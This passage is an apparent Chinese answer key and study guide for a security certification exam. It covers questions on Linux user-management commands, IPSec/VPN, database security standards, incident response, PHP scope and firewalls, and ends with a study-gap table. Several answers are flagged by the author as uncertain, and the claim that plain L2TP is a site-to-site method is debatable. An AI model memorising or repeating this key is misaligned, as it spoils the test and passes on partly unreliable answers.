C. groupdel
D. useradd


**答案：A、C、D（usermod、groupdel、useradd）**

- `usermod` ✅ 修改用户、`useradd` ✅ 新增用户、`groupdel` ✅ 删除组
- `mkdir` ❌ 建目录，与用户管理无关

</details>

<details>
<summary>4. VPN 组网中常用的站点到站点接入方式是（ ）</summary>

A. L2TP
B. IPSEC
C. GRE+IPSEC
D. L2TP+IPSEC


**答案：A、B、C、D（L2TP、IPSEC、GRE+IPSEC、L2TP+IPSEC）**

解析：站点到站点（Site-to-Site）可用 **纯 IPSec**、**GRE+IPSec**（可跑动态路由）、**L2TP+IPSec**（二层隧道 + 加密），L2TP 本身也常作为其中一环。四项都属常见组合。

</details>

<details>
<summary>5. 下面哪些标准可用于评估数据库的安全级别？</summary>

A. TCSEC
B. IFTSEC
C. CC DBMS.PP
D. GB17859-1999


**答案：A、C、D（TCSEC、CC DBMS.PP、GB17859-1999）**

- `TCSEC`（橙皮书）✅ 最早的可信计算机安全评估标准，含数据库解释
- `CC DBMS.PP` ✅ 通用准则下的数据库保护轮廓
- `GB17859-1999` ✅ 我国《计算机信息系统安全保护等级划分准则》
- `IFTSEC` ❌ **不存在这个标准**（是干扰项）

⚠️ 把握中等。

</details>

<details>
<summary>6. 在应急响应流程中，以下（ ）方法适合收集信息</summary>

A. 监控系统
B. 系统日志分析
C. 询问用户
D. 随机抽样调查


**答案：A、B、C（监控系统、系统日志分析、询问用户）**

- 监控系统 ✅、日志分析 ✅、询问用户 ✅
- 随机抽样调查 ❌ 抽样统计解决不了"这一次事件的证据"

</details>

<details>
<summary>7. 关于函数中变量的定义，哪些说法是正确的？</summary>

A. 即使函数外已经定义了该变量，函数内部仍然可能定义
B. 如果一个函数已经定义了 name 变量，那么其他的函数就不能再定义
C. 函数可以直接引用函数外部定义过的变量
D. 函数内部只能定义一个变量


**答案：A（只有 A 正确）**

- A ✅ 即使函数外已定义同名变量，函数内部仍可定义（局部变量作用域独立）
- B ❌ 一个函数定义了 name，其他函数不能定义 —— **错**，各函数局部变量互不影响
- C ❌ 函数可以直接引用函数外部定义的变量 —— **错**，PHP 需要 `global` 或 `$GLOBALS`，否则用不到
- D ❌ 函数内部只能定义一个变量 —— **错**

⚠️ 把握中等。这题是"选正确的"（和前面几道"选错误的"方向相反，**审题别搞反**）。

</details>

<details>
<summary>8. 操作系统安全主要包括（ ）等方面</summary>

A. 账户密码安全和文件共享安全
B. 文件权限管理和用户权限管理
C. 日志审计和远程访问权限管理
D. 文件夹选项和安全选项


**答案：A、B、C**

- A ✅ 账户密码安全 + 文件共享安全
- B ✅ 文件权限管理 + 用户权限管理
- C ✅ 日志审计 + 远程访问权限管理
- D ❌ "文件夹选项和安全选项"是 Windows 界面里的设置项，不是"操作系统安全"的层次划分

⚠️ 把握中等。

</details>

<details>
<summary>9. IKE 的首要能力包括（ ）</summary>

A. 建立 IPSec 安全联盟
B. 防御重放攻击
C. 数据源验证
D. 自动协商交换密钥


**答案：A、B、C、D**

- 建立 IPSec 安全联盟（SA）✅ —— IKE 的核心任务
- 防御重放攻击 ✅ —— 用 nonce/序列号
- 数据源验证 ✅ —— 身份认证
- 自动协商交换密钥 ✅ —— DH 交换

解析：IKE 就是"为 IPSec 协商 SA + 认证对端 + 安全交换密钥"的协议，四项都是它的能力。

</details>

<details>
<summary>10. 防火墙的主要技术有哪些？</summary>

A. 简单包过滤技术
B. 状态检测包过滤技术
C. 应用代理技术
D. 复合技术


**答案：A、B、C、D**

- 包过滤（A）✅、状态检测包过滤（B）✅、应用代理（C）✅、复合型（D）✅

解析：防火墙发展脉络 = **包过滤 → 状态检测 → 应用代理 → 复合型（多种技术组合，现在的主流）**。

</details>

---

## 三、这套题暴露的知识缺口（按出现次数排序）

| 主题 | 出现题数 | 你该补的 |
|---|---|---|
| **数据库**（检查点/日志/安全级别/数据字典） | 5 题 | 王珊《数据库系统概论》第 10–11 章（恢复技术、并发控制） |
| **IPSec / VPN / IKE** | 4 题 | SA 数量计算、GRE over IPSec、IKE 的四个能力 |
| **入侵检测 / 防火墙** | 3 题 | IDS 四类信息源、包过滤依据字段 |
| **Linux / Shell** | 3 题 | `-e/-f/-b/-c/-d` 判断符、Vim 三模式、用户管理命令 |
| **密码学基础概念** | 3 题 | 密码体制五要素、hash 的四种叫法、恺撒 |
| **应急响应** | 2 题 | 目标 = 最小化影响；处置第一步 = 断网 |
| **DNS / ARP** | 2 题 | DNS 欺骗三手段、ARP 欺骗实质 |
| **取证分类** | 1 题 | 静态数据 vs 动态数据 |
| **PHP / 弱类型** | 2 题 | 类与实例、私有方法命名、函数作用域 |

> **最省力的补法**：把上表前 4 行（数据库、IPSec、IDS/防火墙、Linux/Shell）各花 20 分钟过一遍教材目录，比刷 100 道题有用——因为**同一个知识点会以不同问法反复出现**。